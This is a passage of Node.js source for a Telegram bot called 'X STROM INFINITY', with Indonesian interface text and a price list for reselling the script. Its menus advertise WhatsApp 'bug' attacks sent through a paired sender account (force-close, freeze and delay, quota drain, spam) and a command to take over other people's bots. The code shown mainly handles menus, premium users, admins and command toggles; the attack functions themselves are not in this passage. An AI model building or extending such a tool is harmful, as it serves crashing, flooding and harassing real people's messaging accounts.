    if (!fs.existsSync("./database/admins.json")) {
      adminList = [];
      return;
    }

    const data = fs.readFileSync("./database/admins.json", "utf8");

   
    adminList = JSON.parse(data || "[]").map(id => id.toString());

  } catch (err) {
    console.log("⚠️ Gagal load admin:", err.message);
    adminList = [];
  }
}
/// ---- SLEEP ---- ///
function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

/// ---- CHECK PREMIUM ---- ///
function isPremium(userId) {
  return premiumUsers.includes(userId.toString());
}

/// ---- CHECK OWNER ---- ///
function isOwner(id) {
  return ownerUsers.includes(id.toString());
}

/// ---- LOAD OWNER ---- ///
function loadOwner() {
  try {
    if (!fs.existsSync(ownerFile)) return [];
    return JSON.parse(fs.readFileSync(ownerFile, "utf8") || "[]");
  } catch {
    return [];
  }
}
/// ------ Check Sender ------- \\\
function isSender(userId) {
  return senderUsers.includes(String(userId));
}
// -------- Anti foto ---------- ///
function loadAntiFoto() {
  try {
    if (!fs.existsSync(antiFotoFile)) return []
    return JSON.parse(fs.readFileSync(antiFotoFile))
  } catch {
    return []
  }
}


function saveAntiFoto(data) {
  fs.writeFileSync(antiFotoFile, JSON.stringify(data, null, 2))
}

let antiFotoGroups = loadAntiFoto()

/// ------- ANTI VIDIO ------- ///
function loadAntiVideo() {
  try {
    if (!fs.existsSync(antiVideoFile)) return []
    return JSON.parse(fs.readFileSync(antiVideoFile))
  } catch {
    return []
  }
}

function saveAntiVideo(data) {
  fs.writeFileSync(antiVideoFile, JSON.stringify(data, null, 2))
}

let antiVideoGroups = loadAntiVideo()


/// cmd of/on ///
function loadCmdMode() {
  try {
    if (!fs.existsSync(CMD_FILE)) {
      fs.writeFileSync(CMD_FILE, JSON.stringify({ disabled: [] }, null, 2));
    }

    const data = JSON.parse(fs.readFileSync(CMD_FILE));

    return {
      disabled: Array.isArray(data.disabled) ? data.disabled : []
    };

  } catch (e) {
    return { disabled: [] };
  }
}

function saveCmdMode(data) {
  fs.writeFileSync(CMD_FILE, JSON.stringify(data, null, 2));
}
/// midlaware Cmd on / of ///
bot.use((ctx, next) => {
  const data = loadCmdMode();

  const text = ctx.message?.text || ctx.callbackQuery?.data || "";

  if (!text.startsWith("/")) return next(); 

  const cmd = text
    .split(" ")[0]
    .replace(/^\/+/, "")
    .replace(/@.+$/, "")
    .toLowerCase()
    .trim();

  const userId = ctx.from?.id?.toString();

  const isAdminUser =
    adminList.includes(userId) || ownerUsers.includes(userId);

  const disabled = Array.isArray(data?.disabled) ? data.disabled : [];

  // console.log("CMD:", cmd);
// console.log("DISABLED:", disabled);

  if (disabled.includes(cmd)) {
    if (isAdminUser) return next();
    return ctx.reply("⛔ Command ini sedang dinonaktifkan owner");
  }

  return next();
});
/// ---- GROUP ONLY ---- ///
bot.use((ctx, next) => {
  const groupMode = getGroupMode();

  if (groupMode === "on" && ctx.chat.type === "private") {
    return ctx.reply(`
🔒 𝐆𝐑𝐎𝐔𝐏 𝐎𝐍𝐋𝐘 𝐌𝐎𝐃𝐄

Bot ini hanya bisa digunakan di dalam group.
Silakan gunakan perintah di group.

NOTE: KALO MAU BELI KE @SASUKEXDEV
`);
  }

  return next();
});
/// ---- SELF / PUBLIC MODE ---- ///
bot.use((ctx, next) => {
  const mode = getMode();

  if (mode === "self" && !isOwner(ctx.from.id)) {

    if (ctx.callbackQuery) {
      return ctx.answerCbQuery("🔒 BOT DI KUNCI OWNER", { show_alert: true });
    }

    return; 
  }

  return next();
});
// ===== Tracker ===== // ontol
const commandList = new Set();

const originalCommand = bot.command.bind(bot);

bot.command = (cmd, ...args) => {
  commandList.add(cmd);
  return originalCommand(cmd, ...args);
};
/// -------- ( menu utama ) --------- \\\
function mainMenu(ctx) {
  const username = ctx.from.username
    ? "@" + ctx.from.username
    : ctx.from.first_name;
   const premium = isPremiumUser(ctx);
    
   const koneksi = sock?.user ? "Yes" : "No";

  userState[ctx.from.id] = "home";

  return ctx.replyWithPhoto(
    MenuPhoto,
    {
      caption: `
<pre><code class="language-javascript">⬡═―⧼ <b>𝐗 𝐒𝐓𝐑𝐎𝐌 𝐈𝐍𝐅𝐈𝐍𝐈𝐓𝐘</b> ⧽―═⬡
◉ ᴀᴜᴛʜᴏʀ : @SASUKEXDEV
◉ ᴠᴇʀꜱɪᴏɴ : 11.0
◉ ᴘʀᴇꜰɪx : ( / )

⬡═―⧼ <b>STATUS BOT</b> ⧽―═⬡
◉ sᴛᴀᴛᴜs : ${premium ? "Yes" : "No"}
◉ ᴜꜱᴇʀɴᴀᴍᴇ : ${username}
◉ ᴜꜱᴇʀ-ɪᴅ : ${ctx.from.id}
◉ sᴛᴀᴛᴜs sᴇɴᴅᴇʀ : ${koneksi}
◉ ʀᴜɴᴛɪᴍᴇ : ${getRuntime()}

<b>𝚂𝚎𝚕𝚕𝚎𝚌𝚝 𝚃𝚑𝚎 𝙼𝚎𝚗𝚞 𝙱𝚞𝚝𝚝𝚘𝚗</b></code></pre>    
 `,
      parse_mode: "HTML",

      
      reply_markup: {
        inline_keyboard: [
          [
              {
                text: "SETTINGS",
                callback_data: "menu_owner",
                style: "Success", 
                icon_custom_emoji_id: "5390821003209243904"
              },
              {
                text: "BUGS",
                callback_data: "menu_bug",
                style: "danger", 
                icon_custom_emoji_id: "5393451614843467174"
              }
            ],
            [
              {
                text: "THANKS",
                callback_data: "menu_tqyou",
                style: "primary", 
                icon_custom_emoji_id: "5305629674058061875"
              }
          ]
        ]
      }
    }
  );
}

bot.start((ctx) => mainMenu(ctx));

bot.action("menu_bug", async (ctx) => {
  await ctx.answerCbQuery();

 
  if (userState[ctx.from.id] === "bug") return;

  userState[ctx.from.id] = "bug";

  try {
    await ctx.editMessageMedia(
      {
        type: "photo",
        media: bugPhoto,
        caption: `
<blockquote><b>COMMAND BUG</b>
══════════════════════
<b>PILIH MENU BUG DI BAWAH YA</b>
══════════════════════
<tg-emoji emoji-id="5420323339723881652">⚠️</tg-emoji> STATUS : ● ACTIVE READY
</blockquote>`,
        parse_mode: "HTML"
      },
      {
        
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "VISIBLE",
                callback_data: "menu_visible",
                style: "danger", 
                icon_custom_emoji_id: "5393451614843467174"
              },
              {
                text: "SPAM MURBUG",
                callback_data: "menu_invisible",
                style: "primary", 
                icon_custom_emoji_id: "5305629674058061875"
              }
            ],
            [
             {
              text: "「🔙」メインコース",
              callback_data: "back_home",
              style: "success",
              icon_custom_emoji_id: "5390821003209243904", 
             }
            ]
          ]
        }
      }
    );
  } catch (err) {
    
    if (
      err.description &&
      err.description.includes("message is not modified")
    ) {
      return;
    }

    console.log("BUG MENU ERROR:", err);
  }
});

bot.action("menu_visible", async (ctx) => {
  await ctx.answerCbQuery();

 
  if (userState[ctx.from.id] === "visible") return;

  userState[ctx.from.id] = "visible";

  try {
    await ctx.editMessageMedia(
      {
        type: "photo",
        media: bugPhoto,
        caption: `
<pre><code class="language-javascript">⬡═―⧼ 𝑽͒𝒊͠𝒔͢𝒊͒𝒃͠𝒍͢𝒆 𝑩͒𝒖͠𝒈͢𝒔 ⧽―═⬡
│ ◉ /Xinfi - Blank Drive
│
│ ◉ /xforce - Forclose 
│ 
│ ◉ /kulkas - Frezee X Delay
│ 
│ ◉ /Xbuldo - Drain Qouta 
╰────────────</code></pre>
`,
        parse_mode: "HTML"
      },
      {
        
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "「🔙」メインコース",
                callback_data: "menu_bug",
                style: "danger", 
                icon_custom_emoji_id: "5390821003209243904"
              }
            ]
          ]
        }
      }
    );
  } catch (err) {
    
    if (
      err.description &&
      err.description.includes("message is not modified")
    ) {
      return;
    }

    console.log("BUG MENU ERROR:", err);
  }
});

bot.action("menu_invisible", async (ctx) => {
  await ctx.answerCbQuery();

 
  if (userState[ctx.from.id] === "invisible") return;

  userState[ctx.from.id] = "invisible";

  try {
    await ctx.editMessageMedia(
      {
        type: "photo",
        media: MenuPhoto,
        caption: `
<pre><code class="language-javascript">⬡═―⧼ 𝑩͒𝒆͠𝒃͢𝒂͒𝒔 𝑺͒𝒑͠𝒂͢𝒎 ⧽―═⬡
│ ◉ /Xstrom - Delay for murbug
│
│ ◉ /okep - Delay for murbug
│
│ ◉ /Xspam - Delay invisible murbug
│
│ ◉ /Xbugs - Delay Dark murbug
╰────────────</code></pre>
`,
        parse_mode: "HTML"
      },
      {
        
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "「🔙」メインコース",
                callback_data: "menu_bug",
                style: "danger", 
                icon_custom_emoji_id: "5305629674058061875"
              }
            ]
          ]
        }
      }
    );
  } catch (err) {
    
    if (
      err.description &&
      err.description.includes("message is not modified")
    ) {
      return;
    }

    console.log("BUG MENU ERROR:", err);
  }
});

bot.action("menu_owner", async (ctx) => {
  await ctx.answerCbQuery();

  if (userState[ctx.from.id] === "ownet") return;
  userState[ctx.from.id] = "owner";

  try {
    await ctx.editMessageMedia(
      {
        type: "photo",
        media: bugPhoto,
        caption: `
<pre><code class="language-javascript">╭〔 𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑴͒𝒖͢𝒓͠𝒃𝒖͒𝒈͢ 〕
│ ◉ /addgroupremium → add prem gc
│ ◉ /delgrouppremium → hapus prem
│ ◉ /blockcmd → block cmd
│ ◉ /bukacmd → buka block
│ ◉ /listcmd → list block and unc
│ ◉ /setcd → set cooldown
│ ◉ /self →Mainteche
│ ◉ /public →untuk public 
╰────────
╭〔 𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔  𝑺͒𝒆͢𝒏͠𝒅𝒆͒𝒓͢ 〕
│ ◉ /reqpair → tambah akses
│ ◉ /resetsession  → reset sesion
╰────────
╭〔 𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑨͒𝒅͢𝒎͠𝒊𝒏͒ 〕
│ ◉ /addadmin → tambah admin
│ ◉ /deladmin → hapus admin
│ ◉ /listadmin → list admin
╰────────
╭〔 𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑼͒𝒔͢𝒆͠𝒓͒ 〕
│ ◉ /addprem → add premium
│ ◉ /delprem → hapus prem
│ ◉ /listprem → list prem
│ ◉ /cekstatus → cek status
╰────────</code></pre>`,
        parse_mode: "HTML"
      },
      {
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "「🔙」メインコース",
                callback_data: "back_home",
                style: "danger", 
                icon_custom_emoji_id: "5393451614843467174"
              }
            ]
          ]
        }
      }
    );
  } catch (err) {
    if (
      err.description &&
      err.description.includes("message is not modified")
    ) return;

    console.log("TOOLS MENU ERROR:", err);
  }
});

bot.action("back_home", async (ctx) => {
  await ctx.answerCbQuery();

 
  if (userState[ctx.from.id] === "home") return;

  userState[ctx.from.id] = "home";

  const username = ctx.from.username
    ? "@" + ctx.from.username
    : ctx.from.first_name;
   const premium = isPremiumUser(ctx);
    
   const koneksi = sock?.user ? "Yes" : "No";

  try {
    await ctx.editMessageMedia(
      {
        type: "photo",
        media: bugPhoto,
        caption: `
<pre><code class="language-javascript">⬡═―⧼ <b>𝐗 𝐒𝐓𝐑𝐎𝐌 𝐈𝐍𝐅𝐈𝐍𝐈𝐓𝐘</b> ⧽―═⬡
◉ ᴀᴜᴛʜᴏʀ : @SASUKEXDEV
◉ ᴠᴇʀꜱɪᴏɴ : 11.0
◉ ᴘʀᴇꜰɪx : ( / )

⬡═―⧼ <b>STATUS BOT</b> ⧽―═⬡
◉ sᴛᴀᴛᴜs : ${premium ? "Yes" : "No"}
◉ ᴜꜱᴇʀɴᴀᴍᴇ : ${username}
◉ ᴜꜱᴇʀ-ɪᴅ : ${ctx.from.id}
◉ sᴛᴀᴛᴜs sᴇɴᴅᴇʀ : ${koneksi}
◉ ʀᴜɴᴛɪᴍᴇ : ${getRuntime()}

<b>𝚂𝚎𝚕𝚕𝚎𝚌𝚝 𝚃𝚑𝚎 𝙼𝚎𝚗𝚞 𝙱𝚞𝚝𝚝𝚘𝚗</b></code></pre>`,
        parse_mode: "HTML"
      },
      {
       
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "SETTINGS",
                callback_data: "menu_owner",
                style: "Success", 
                icon_custom_emoji_id: "5390821003209243904"
              },
              {
                text: "BUGS",
                callback_data: "menu_bug",
                style: "danger", 
                icon_custom_emoji_id: "5393451614843467174"
              }
            ],
            [
              {
                text: "THANKS",
                callback_data: "menu_tqyou",
                style: "primary", 
                icon_custom_emoji_id: "5305629674058061875"
              }
            ]
          ]
        }
      }
    );
  } catch (err) {
    if (
      err.description &&
      err.description.includes("message is not modified")
    ) {
      return;
    }

    console.log("BACK HOME ERROR:", err);
  }
});

bot.action("menu_tqyou", async (ctx) => {
  await ctx.answerCbQuery();

 
  if (userState[ctx.from.id] === "tqyou") return;

  userState[ctx.from.id] = "tqyou";

  const username = ctx.from.username
    ? "@" + ctx.from.username
    : ctx.from.first_name;

  try {
    await ctx.editMessageMedia(
      {
        type: "photo",
        media: bugPhoto,
        caption: `
<pre><code class="language-javascript">
⬡═―⧼ <b>SUPPORTER</b> ⧽―═⬡
◉ Allah SWT ( Good )
◉ Family ( Good )
◉ Sasuke ( Author )
◉ Pipit ( MY LOVEE )
◉ Kimiro ( Support )
◉ Ramji ( Support )
◉ All haters ( Support )
◉ All Buyer ( Support )
◉ All Partner ( Support )

<b>Thanks All Supporter</b></code></pre>`,
        parse_mode: "HTML"
      },
      {
       
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "TOOLS",
                callback_data: "menu_tools",
                style: "Success", 
                icon_custom_emoji_id: "5305629674058061875"
              },
              {
                text: "HARGA",
                callback_data: "menu_harga",
                style: "primary", 
                icon_custom_emoji_id: "5390821003209243904"
              }
            ],
            [
              {
                text: "「🔙」メインコース",
                callback_data: "back_home",
                style: "danger", 
                icon_custom_emoji_id: "5393451614843467174"
              }
            ]
          ]
        }
      }
    );
  } catch (err) {
    if (
      err.description &&
      err.description.includes("message is not modified")
    ) {
      return;
    }

    console.log("BACK HOME ERROR:", err);
  }
});

bot.action("menu_tools", async (ctx) => {
  await ctx.answerCbQuery();

 
  if (userState[ctx.from.id] === "tools") return;

  userState[ctx.from.id] = "tools";

  const username = ctx.from.username
    ? "@" + ctx.from.username
    : ctx.from.first_name;

  try {
    await ctx.editMessageMedia(
      {
        type: "photo",
        media: bugPhoto,
        caption: `
<pre><code class="language-javascript">
⸙ 𝗧𝗢𝗢𝗟𝗦 𝗠𝗘𝗡𝗨 ⸙

▢ /ceksender
╰➤ cek sender on/off
▢ /tiktokdl
╰➤ Tiktok dl
▢ /tofotolive
╰➤ foto live inti nyw
▢ /groupon atau /groupoff
╰➤ Group Only / non only
▢ /rasukbot 
╰➤ merasuki bot orang 
▢ /cekemoji 
╰➤ Cek Id Emoji Premium Ya lek
▢ /play 
╰➤ Search Music Song download 
▢ /tourl 
╰➤ mengubah gambar atau video jadi link url
▢ /antifoto onn/off
╰➤ dilarang kirim foto di gb atau boleh kalo onn
▢ /antivideo onn/off
╰➤ dilarang atau di perbolehkan kirim video di gb
▢ /runtime
╰➤ check waktu bot hidup 
▢ /bukacmd {nama pitur nya}
╰➤ mengaftifkan comand 
▢ /blockcmd {nama pitur}
╰➤ menonaktifkan command 
▢ /listcmd
╰➤ list comand aktif dan non aktif</code></pre>`,
        parse_mode: "HTML"
      },
      {
       
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "「🔙」メインコース",
                callback_data: "menu_tqyou",
                style: "Success", 
                icon_custom_emoji_id: "5305629674058061875"
              }
            ]
          ]
        }
      }
    );
  } catch (err) {
    if (
      err.description &&
      err.description.includes("message is not modified")
    ) {
      return;
    }

    console.log("BACK HOME ERROR:", err);
  }
});

bot.action("menu_harga", async (ctx) => {
  await ctx.answerCbQuery();

 
  if (userState[ctx.from.id] === "harga") return;

  userState[ctx.from.id] = "harga";

  const username = ctx.from.username
    ? "@" + ctx.from.username
    : ctx.from.first_name;

  try {
    await ctx.editMessageMedia(
      {
        type: "photo",
        media: bugPhoto,
        caption: `
<pre><code class="language-javascript">
╔════════════════════
║ ⧼ 𝐗 𝐒𝐓𝐑𝐎𝐌 𝐈𝐍𝐅𝐈𝐍𝐈𝐓𝐘 ⧽
╠════════════════════
║ ⧼ 𝗟𝗜𝗦𝗧 𝗛𝗔𝗥𝗚𝗔 𝗦𝗖𝗥𝗜𝗣𝗧 ⧽
╠════════════════════
║⌬ FREE UPDATE: Rp 10.000/10K
║⌬ RESELLER: Rp 20.000/20K
║⌬ PARTNER: Rp 35.000/35K
║⌬ MODERATOR: Rp 45.000/45K
║⌬ OWNER: Rp 60.000/60K
║⌬ CREATOR: Rp 80.000/80k
╠════════════════════
║⚠️NOTE: NO MERUSAK HARGA 
║SCRIPT SESUAI DENGAN
║HARGA NYA TERIMAKASIH‼️
╠════════════════════
║CONNACT @SASUKEXDEV
╚═════════════════════</code></pre>`,
        parse_mode: "HTML"
      },
      {
       
        reply_markup: {
          inline_keyboard: [
            [
              {
                text: "DEVELOPER",
                url: `https://t.me/SASUKEXDEV`,
                style: "Primary", 
                icon_custom_emoji_id: "5305629674058061875"
              }],
              [
               {
                text: "「🔙」メインコース",
                callback_data: "menu_tqyou",
                style: "Success", 
                icon_custom_emoji_id: "5390821003209243904"
              }
            ]
          ]
        }
      }
    );
  } catch (err) {
    if (
      err.description &&
      err.description.includes("message is not modified")
    ) {
      return;
    }

    console.log("BACK HOME ERROR:", err);
  }
});
/// ------ ( Plugins ) ------- \\\
function getUserId(ctx) {
  const args = ctx.message.text.split(" ");
  if (args.length < 2) return null;

  return args[1].replace(/[^0-9]/g, ""); 
}

/// CASE BUAT OWNER MENU ///
bot.command("cekstatus", async (ctx) => {
  try {
    let target = ctx.from;

  
    if (ctx.message.reply_to_message) {
      target = ctx.message.reply_to_message.from;
    }

    const userId = target.id.toString();
    const firstName = target.first_name || "-";
    const lastName = target.last_name || "";
    const fullName = `${firstName} ${lastName}`.trim();
    const username = target.username ? `@${target.username}` : "Tidak ada username";

   
    const isUserPremium = premiumUsers.includes(userId);
    const isUserAdmin = adminList.includes(userId);
    const isUserOwner = ownerUsers.includes(userId);

    let status = "Non Access ❌";

    if (isUserOwner) {
      status = "Owner 👑";
    } else if (isUserAdmin) {
      status = "Admin ⚡";
    } else if (isUserPremium) {
      status = "Premium 💎";
    }

  
    let groupStatus = "Private Chat";
    if (ctx.chat.type !== "private") {
      groupStatus = isGroupPremium(ctx.chat.id)
        ? "Group Premium ✅"
        : "Group Non Premium ❌";
    }

    const teks = `
<blockquote><strong>「 CEK STATUS USER 」</strong></blockquote>
👤 Nama: ${fullName}
🆔 ID: <code>${userId}</code>
🔗 Username: ${username}
💎 Status: ${status}
🏷️ Group: ${groupStatus}
💬 Chat ID: <code>${ctx.chat.id}</code>
`;

    await ctx.reply(teks, {
      parse_mode: "HTML"
    });

  } catch (e) {
    console.error("CEKPREM ERROR:", e);

    await ctx.reply(
      `❌ Error saat cek premium\n${e.message}`
    );
  }
});

bot.command("ceksender", checkOwner, checkAdmin, async (ctx) => {
  try {
    const waStatus = sock && sock.user
      ? "Terhubung"
      : "Tidak Terhubung";

    const message = `
<blockquote>
┏━━━━━━━━━━━━━━━━━━━━
┃ STATUS WHATSAPP
┣━━━━━━━━━━━━━━━━━━━━
┃ ⌬ STATUS : ${waStatus}
┗━━━━━━━━━━━━━━━━━━━━
</blockquote>
`;

    await ctx.reply(message, {
      parse_mode: "HTML"
    });

  } catch (error) {
    console.error("Gagal menampilkan status bot:", error);
    ctx.reply("❌ Gagal menampilkan status bot.");
  }
});

bot.command("listcmd", checkAdmin, async (ctx) => {
  const data = loadCmdMode();
  const disabled = Array.isArray(data?.disabled) ? data.disabled : [];

  const allCommands = [...commandList];

  const active = allCommands.filter(c => !disabled.includes(c));

  const activeList = active.length
    ? active.map(c => `➤ /${c}`).join("\n")
    : "Tidak ada";

  const disabledList = disabled.length
    ? disabled.map(c => `➤ /${c}`).join("\n")
    : "Tidak ada";

  return ctx.replyWithPhoto(
    { source: fs.readFileSync("./image/SASUKE.jpg") },
    {
      caption:
`<pre>📊 SYSTEM COMMAND

┌─ ✅ CMD AKTIF
${activeList}

└─ ⛔ CMD NONAKTIF
${disabledList}</pre>`,
      parse_mode: "HTML"
    }
  );
});

bot.command("addgrouprem", checkOwner, async (ctx) => {
  try {
   
    if (ctx.chat.type === "private") {
      return ctx.reply("❌ Command ini hanya bisa digunakan di group");
    }

    const groupId = ctx.chat.id.toString();
    let premiumGroups = loadPremiumGroups();

    
    if (premiumGroups.includes(groupId)) {
      return ctx.reply("⚠️ Group ini sudah PREMIUM");
    }

  
    premiumGroups.push(groupId);

    savePremiumGroups(premiumGroups);

    return ctx.reply("✅ Group berhasil dijadikan PREMIUM");
  } catch (err) {
    console.error(err);
    ctx.reply("❌ Terjadi error");
  }
});

bot.command("delgroupprem", checkOwner, async (ctx) => {
  try {
    
    if (ctx.chat.type === "private") {
      return ctx.reply("❌ Command ini hanya bisa digunakan di group");
    }

    const groupId = ctx.chat.id.toString();
    let premiumGroups = loadPremiumGroups();

    
    if (!premiumGroups.includes(groupId)) {
      return ctx.reply("⚠️ Group ini bukan premium");
    }

    
    premiumGroups = premiumGroups.filter(id => id !== groupId);

    savePremiumGroups(premiumGroups);

    return ctx.reply("✅ Group berhasil dihapus dari PREMIUM");
  } catch (err) {
    console.error(err);
    ctx.reply("❌ Terjadi error");
  }
});

bot.command("addadmin", checkOwner, (ctx) => {
  const userId = getUserId(ctx)?.toString();
  if (!userId) return ctx.reply("Example: /addadmin 123");

  if (adminList.includes(userId)) {
    return ctx.reply(`✅ User ${userId} sudah admin.`);
  }

  addAdmin(userId);
  ctx.reply(`✅ Berhasil tambah ${userId} jadi admin`);
});


bot.command("addprem", checkAdmin, (ctx) => {
  const userId = getUserId(ctx)?.toString();
  if (!userId) return ctx.reply("Example: /addprem 123");

  if (premiumUsers.includes(userId)) {
    return ctx.reply(`✅ User ${userId} sudah premium.`);
  }

  premiumUsers.push(userId);
  saveJSON(premiumFile, premiumUsers);

  ctx.reply(`✅ Berhasil tambah ${userId} jadi premium`);
});


bot.command("deladmin", checkOwner, (ctx) => {
  const userId = getUserId(ctx)?.toString();
  if (!userId) return ctx.reply("Example: /deladmin 123");

  if (!adminList.includes(userId)) {
    return ctx.reply(`❌ User ${userId} tidak ada di admin.`);
  }

  removeAdmin(userId);
  ctx.reply(`🚫 Berhasil hapus ${userId} dari admin`);
});


bot.command("delprem", checkAdmin, (ctx) => {
  const userId = getUserId(ctx)?.toString();
  if (!userId) return ctx.reply("Example: /delprem 123");

  if (!premiumUsers.includes(userId)) {
    return ctx.reply(`❌ User ${userId} tidak ada di premium.`);
  }

  premiumUsers = premiumUsers.filter(id => id !== userId);
  saveJSON(premiumFile, premiumUsers);

  ctx.reply(`🚫 Berhasil hapus ${userId} dari premium`);
});

bot.command("antivideo", async (ctx) => {
  try {
   
    if (ctx.chat.type === "private") {
      return ctx.reply("❌ Hanya bisa di group");
    }

    const chatId = ctx.chat.id.toString();

    
    const member = await ctx.getChatMember(ctx.from.id);
    if (!["administrator", "creator"].includes(member.status)) {
      return ctx.reply("❌ Hanya admin yang bisa pakai command ini");
    }

    const args = ctx.message.text.split(" ")[1];
    if (!args) {
      return ctx.reply("📌 Format: /antivideo on /off");
    }

  
    if (args === "on") {
      if (!antiVideoGroups.includes(chatId)) {
        antiVideoGroups.push(chatId);
        saveAntiVideo(antiVideoGroups);
      }
      return ctx.reply("✅ Anti video aktif di grup ini");
    }

   
    if (args === "off") {
      antiVideoGroups = antiVideoGroups.filter(id => id !== chatId);
      saveAntiVideo(antiVideoGroups);
      return ctx.reply("❌ Anti video dimatikan");
    }

    return ctx.reply("📌 Gunakan: /antivideo on /off");
  } catch (err) {
    console.error(err);
    ctx.reply("❌ Terjadi error");
  }
});

bot.on("video", async (ctx) => {
  const chatId = ctx.chat.id.toString()
  if (!antiVideoGroups.includes(chatId)) return

  try {
    await ctx.deleteMessage()

    await ctx.reply(
      `⚠️ @${ctx.from.username || ctx.from.first_name}\n🚫 Dilarang mengirim video di grup ini!`,
      { parse_mode: "Markdown" }
    )

  } catch (err) {
    console.log("Error:", err.message)
  }
})


bot.command("antifoto", async (ctx) => {
  if (ctx.chat.type === "private") {
    return ctx.reply("❌ Hanya bisa di group")
  }

  
  const member = await ctx.getChatMember(ctx.from.id)
  if (!["administrator", "creator"].includes(member.status)) {
    return ctx.reply("❌ Hanya admin yang bisa pakai command ini")
  }

  const args = ctx.message.text.split(" ")[1]
  if (!args) return ctx.reply("📌 Format: /antifoto on /off")

  const chatId = ctx.chat.id.toString()

  if (args === "on") {
    if (!antiFotoGroups.includes(chatId)) {
      antiFotoGroups.push(chatId)
      saveAntiFoto(antiFotoGroups)
    }
    return ctx.reply("✅ Anti foto aktif di grup ini")
  }

  if (args === "off") {
    antiFotoGroups = antiFotoGroups.filter(id => id !== chatId)
    saveAntiFoto(antiFotoGroups)
    return ctx.reply("❌ Anti foto dimatikan")
  }

  ctx.reply("📌 Gunakan: /antifoto on /off")
})

bot.on("photo", async (ctx) => {
  const chatId = ctx.chat.id.toString()
  if (!antiFotoGroups.includes(chatId)) return

  try {
    await ctx.deleteMessage()

    await ctx.reply(
      `⚠️ @${ctx.from.username || ctx.from.first_name}\n🚫 Dilarang mengirim foto di grup ini!`,
      { parse_mode: "Markdown" }
    )

  } catch (err) {
    console.log("Error:", err.message)
  }
})

bot.command("groupon", (ctx) => {
  if (!isOwner(ctx.from.id)) return ctx.reply("❌ Kamu bukan owner!");

  setGroupMode("on");
  ctx.reply("👥 Group Only berhasil diaktifkan.");
});

bot.command("groupoff", (ctx) => {
  if (!isOwner(ctx.from.id)) return ctx.reply("❌ Kamu bukan owner!");

  setGroupMode("off");
  ctx.reply("🌍 Group Only dimatikan.");
});

bot.command("self", (ctx) => {
  if (!isOwner(ctx.from.id)) return ctx.reply("❌ Kamu bukan owner!");

  setMode("self");
  ctx.reply("🔒 Bot Di kunci Owner.");
});

bot.command("public", (ctx) => {
  if (!isOwner(ctx.from.id)) return ctx.reply("❌ Kamu bukan owner!");

  setMode("public");
  ctx.reply("🔓 Bot di buka oleh Owner.");
});

bot.command("runtime", (ctx) => {
  const uptime = process.uptime();
  const h = Math.floor(uptime / 3600);
  const m = Math.floor((uptime % 3600) / 60);
  const s = Math.floor(uptime % 60);

  ctx.reply(
`┏━━━〔 RUNTIME 〕━━━┓
┃ 🤖 Bot Active
┃ ⏳ ${h} Jam ${m} Menit ${s} Detik
┗━━━━━━━━━━━━━━━━━━┛`
  );
});


bot.command("anticulik", (ctx) => {
  if (!isOwner(ctx.from.id)) return ctx.reply("❌ Khusus owner!");

  const args = ctx.message.text.split(" ")[1];

  if (!args) {
    return ctx.reply("Gunakan:\n/anticulik on\n/anticulik off\n/anticulik autoreject");
  }

  if (args === "on") {
    antiCulik = true;
    autoReject = false;
    ctx.reply("✅ AntiCulik ON");
  } else if (args === "off") {
    antiCulik = false;
    ctx.reply("❌ AntiCulik OFF");
  } else if (args === "autoreject") {
    antiCulik = true;
    autoReject = true;
    ctx.reply("🚫 Auto Reject ON");
  }
});

bot.command("addsafe", (ctx) => {
  if (!isOwner(ctx.from.id)) return;

  if (ctx.chat.type === "private") {
    return ctx.reply("❌ Gunakan di group");
  }

  const id = ctx.chat.id.toString();

  if (whitelistGroups.includes(id)) {
    return ctx.reply("⚠️ Group Sudah di Safe");
  }

  whitelistGroups.push(id);
  saveSafe(whitelistGroups);

  ctx.reply("✅ Group SAFE");
});

bot.command("delsafe", (ctx) => {
  if (!isOwner(ctx.from.id)) return;

  const id = ctx.chat.id.toString();

  whitelistGroups = whitelistGroups.filter(v => v !== id);
  saveSafe(whitelistGroups);

  ctx.reply("❌ SAFE Group dihapus");
});

bot.on("my_chat_member", async (ctx) => {
  try {
    const status = ctx.update.my_chat_member.new_chat_member.status;

    if (status !== "member" && status !== "administrator") return;
    if (!antiCulik) return;

    const chat = ctx.chat;
    const groupId = chat.id;
    const groupName = chat.title;

  
    if (isSafeGroup(groupId)) return;

    const from = ctx.update.my_chat_member.from;

    const userId = from.id;
    const username = from.username ? "@" + from.username : "Tidak ada";
    const fullName = `${from.first_name || ""} ${from.last_name || ""}`.trim();

   
    if (autoReject) {
      try {
        await ctx.telegram.sendMessage(groupId, "🚫 Auto keluar (AntiCulik)");
        await ctx.telegram.banChatMember(groupId, userId).catch(()=>{});
        await ctx.telegram.leaveChat(groupId);
      } catch {}
      return;
    }

   
    pendingGroups.set(groupId, {
      userId,
      username,
      fullName,
      groupName
    });

    
    for (let ownerId of loadOwner()) {
      try {
        await bot.telegram.sendMessage(
          ownerId,
`🚨 BOT DICULIK

📛 Grup : ${groupName}
🆔 ID   : ${groupId}

👤 Pelaku:
• Nama     : ${fullName}
• Username : ${username}
• ID       : ${userId}`,
          {
            reply_markup: {
              inline_keyboard: [
                [
                  { text: "✅ Izinkan", callback_data: `allow_${groupId}` },
                  { text: "❌ Tolak", callback_data: `deny_${groupId}` }
                ]
              ]
            }
          }
        );
      } catch {}
    }

  } catch (err) {
    console.log("AntiCulik error:", err);
  }
});

bot.action(/(allow|deny)_(.+)/, async (ctx) => {
  if (!isOwner(ctx.from.id)) {
    return ctx.answerCbQuery("❌ Bukan owner!", { show_alert: true });
  }

  const action = ctx.match[1];
  const groupId = Number(ctx.match[2]);

  const data = pendingGroups.get(groupId);

  try { await ctx.deleteMessage(); } catch {}

  if (action === "allow") {
    pendingGroups.delete(groupId);

    await ctx.reply("✅ Bot diizinkan");

    try {
      await ctx.telegram.sendMessage(groupId, "✅ Bot diizinkan oleh owner");
    } catch {}
  }

